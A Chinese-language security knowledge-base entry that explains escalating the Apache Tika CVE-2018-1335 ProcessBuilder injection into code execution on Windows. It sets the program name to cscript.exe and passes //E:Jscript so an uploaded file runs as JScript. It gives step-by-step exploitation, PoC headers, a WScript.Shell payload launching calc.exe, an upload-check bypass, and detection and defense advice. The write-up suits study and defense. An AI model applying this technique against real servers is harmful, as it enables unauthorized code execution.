---
id: web-java-rce-processbuilder-array-cmd-injection-cscript-jscript-uploaded-file
title: ProcessBuilder 数组命令注入只有程序名可控时升级任意代码执行：程序名设为 "cscript.exe"、参数注入 //E:Jscript，让上传的 .tmp 文件当作 JScript 脚本执行
type: scenario
domain: web
path: web/java/rce
technique: processbuilder-array-cmd-injection-cscript-jscript-uploaded-file
tags:
- java
- rce
- command-injection
- processbuilder
- cscript
- jscript
- lolbin
- windows
- file-upload
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T04:42:03+08:00'
  notes: '已对照原文全文与图片核对：ProcessBuilder 数组不走 shell（图09）、cscript.exe /? 的 //E:engine 与 scriptname.extension 用法（图11）、X-Tika-OCRTesseractPath: \"cscript.exe\" + X-Tika-OCRLanguage: //E:Jscript、Content-Type image/jp2 绕过 Tika 图像检测、JScript 内容 WScript.Shell 执行 cmd /c calc.exe、最终命令行与原文一致；图12 演示 tika-server-1.16 上 python CVE-2018-1335.py localhost 9998 \"mspaint | notepad\"。未执行 PoC。'
url: /docs/web/java/rce/web-java-rce-processbuilder-array-cmd-injection-cscript-jscript-uploaded-file/
draft: false
kb_aliases:
- ProcessBuilder 数组命令注入绕过
- cscript //E:Jscript 执行上传文件
- cscript 执行 tmp 脚本
- Java 命令注入 cscript 升级
- LOLBin cscript 绕过 ProcessBuilder 限制
- Tika cscript 任意代码执行
- Content-Type image/jp2 绕过图片校验
---

## 一句话结论

Java 侧的命令注入若落在 `ProcessBuilder`/`Runtime.exec` 的字符串数组上（不走 shell、`& > < |` 不解释、往往只能控制"程序名"这一数组首元素），且命令的后续参数里带有内容为攻击者上传文件的临时文件路径时，可以把程序名设为 `"cscript.exe"`（Windows 引号解析忽略其后的拼接尾巴）、把可控参数设为 `//E:Jscript`：Windows Script Host 会把第一个文件参数（扩展名 `.tmp` 无所谓）当 JScript 脚本执行，从而由"只能启动单个程序"升级为完整任意代码执行。

## 原理

- **ProcessBuilder 数组语义**：`new ProcessBuilder(String[] cmd)` 中 `cmd[0]` 是程序，其余是参数；不经过 shell，所以 `&&`、`>`、`<`、`|` 等中继元字符不会被解释，无法在原命令后面拼接额外参数或第二条命令。原文给到的数组形态（Apache Tika `TesseractOCRParser.doOCR`）：
  `cmd = { config.getTesseractPath() + getTesseractProg(), input.getPath(), output.getPath(), "-l", config.getLanguage(), "-psm", config.getPageSegMode(), ... }`
  通过 `X-Tika-OCR*` 头可控的是 `TesseractPath`（程序名，需用双引号包住命令以让 Windows 忽略拼接上的 `tesseract.exe`）、`Language`（`-l` 后的参数）、`PageSegMode`（`-psm` 后的参数）。
- **可控的三部分**：实际命令行是
  `"calc.exe"tesseract.exe C:\...\apache-tika-<id1>.tmp C:\...\apache-tika-<id2>.tmp -l eng -psm 1 txt -c preserve_interword_spaces=0`；
  Tika 会把上传文件写到临时目录并作为第一个输入路径参数传给 tesseract，且该 `.tmp` 文件内容就等于上传内容——因此"程序名 + 第一个 temp 路径 + 第二个 temp 路径"三处可控（一处命令、两处参数）。
- **cscript.exe 的特性**：`Cscript scriptname.extension [option...] [arguments...]`，`//E:engine` 指定脚本引擎（Jscript 或 VBScript），并不靠扩展名判断；把 `Language` 设为 `//E:Jscript` 时，命令变为
  `"cscript.exe"tesseract.exe C:\...\apache-tika-<id1>.tmp ... -l //E:Jscript -psm 1 txt ...`
  cscript 把第一个文件参数 `apache-tika-<id1>.tmp` 当作脚本运行，`//E:Jscript` 选 JScript 引擎，其余固定参数被忽略 → 上传文件里的 JScript 代码被执行（`WScript.Shell` 可再执行任意命令）。
- **绕过上传校验**：直接上传含 JScript 的"图片"会被 Tika 的图像校验拒绝；把请求的 `Content-Type` 设为 `image/jp2`（Tika 按 Content-Type 判定文件类型）即可通过图像检测并交给 OCR 处理，从而让内容进入临时文件。
- **为何引号可行**：Windows CreateProcess 解析命令行时，`"cscript.exe"tesseract.exe` 被识别为程序 `cscript.exe`，引号后面的附加串被忽略。

## 触发条件

- 存在 Java 命令注入点，sink 为 `ProcessBuilder`/`Runtime.exec` 的数组重载（无 shell、无元字符拼接空间）。
- 可控内容至少包括：数组第一个元素（程序名，能在 Windows 下用引号截断其后拼接的固定文本）；某个位于可作开关位置的参数（可设成 `//E:Jscript` 之类）；命令后续参数中包含指向攻击者上传文件（内容可控）的磁盘路径。
- 目标为 Windows（依赖 `cscript.exe`）；远程可达的命令注入入口（如 Apache Tika Server 的 `X-Tika-OCR*` 头）。

## 利用步骤

1. 确认命令注入点及完整命令行形态：程序名如何拼接、后续有哪些参数可设、有没有临时文件路径参数、临时文件内容是否等于上传内容（可用 Process Monitor 之类的进程监视观察）。
2. 设置程序名为引号包裹的 `cscript.exe`：如 Tika 中 `X-Tika-OCRTesseractPath: "cscript.exe"`。
3. 把可开关参数设为脚本引擎选项：如 `X-Tika-OCRLanguage: //E:Jscript`。
4. 准备内容为 JScript 的"图片"文件，`Content-Type: image/jp2`，PUT 到 `/meta`（Tika 解析入口）触发 OCR。
5. 确认命令执行、脚本被 `cscript.exe` 运行（弹计算器 / 回连），再替换 JScript 做任意命令执行。

## PoC

请求头（Tika 场景）：

```text
X-Tika-OCRTesseractPath: "cscript.exe"
X-Tika-OCRLanguage: //E:Jscript
```

上传文件内容（JScript，伪装成 image/jp2 图片上传）：

```js
var oShell = WScript.CreateObject("WScript.Shell");
var oExec = oShell.Exec('cmd /c calc.exe');
```

最终命令形态（原文）：

```text
"cscript.exe"tesseract.exe C:\Users\Test\AppData\Local\Temp\apache-tika-3299124493942985299.tmp C:\Users\Test\AppData\Local\Temp\apache-tika-7317860646082338953.tmp -l //E:Jscript -psm 1 txt -c preserve_interword_spaces=0
```

## 变体与关联

- 关联：[[web-java-component-apache-tika-cve-2018-1335-x-tika-ocr-header-processbuilder]]（同一 CVE 的注入入口：`X-Tika-OCR*` 头 → `processHeaderConfig` 反射 → `doOCR` ProcessBuilder）、[[web-java-rce-exec-overload-semantics-base64-brace-complex-command]]（ProcessBuilder/exec 重载语义与单字符串绕过）。
- 变体：`//E:VBScript` 换成 VBScript；其它 LOLBin（wscript、mshta、rundll32 等）按"首参数即可执行内容文件"的特性类推；若参数位置可控也可直接把 `cscript //E:Jscript <file>` 塞进某个参数。
- 边界：Linux 下无 cscript 且引号规则不同；若没有"内容可控且路径出现在命令参数中"的文件，或数组首元素无法用引号截断后续拼接，则不成立。

## 检测与防御

- 检测：Java 服务进程拉起 `cscript.exe`/`wscript.exe`/`mshta.exe` 等脚本宿主子进程（尤其命令行为 `"cscript.exe"tesseract.exe ...` 形态）；上传请求 Content-Type 为 `image/jp2` 而内容为文本/脚本；Tika 请求带 `X-Tika-OCR*` 头。
- 防御：修复源头命令注入（Tika 升级 1.18+，header 字符白名单）；不要在服务器上暴露 tika-server 给不受信用户；对上传内容做真实类型校验并按白名单重新处理；Windows 侧用 AppLocker/软件限制策略禁止服务进程调用脚本宿主，监控脚本宿主父进程为 Java 服务的告警。
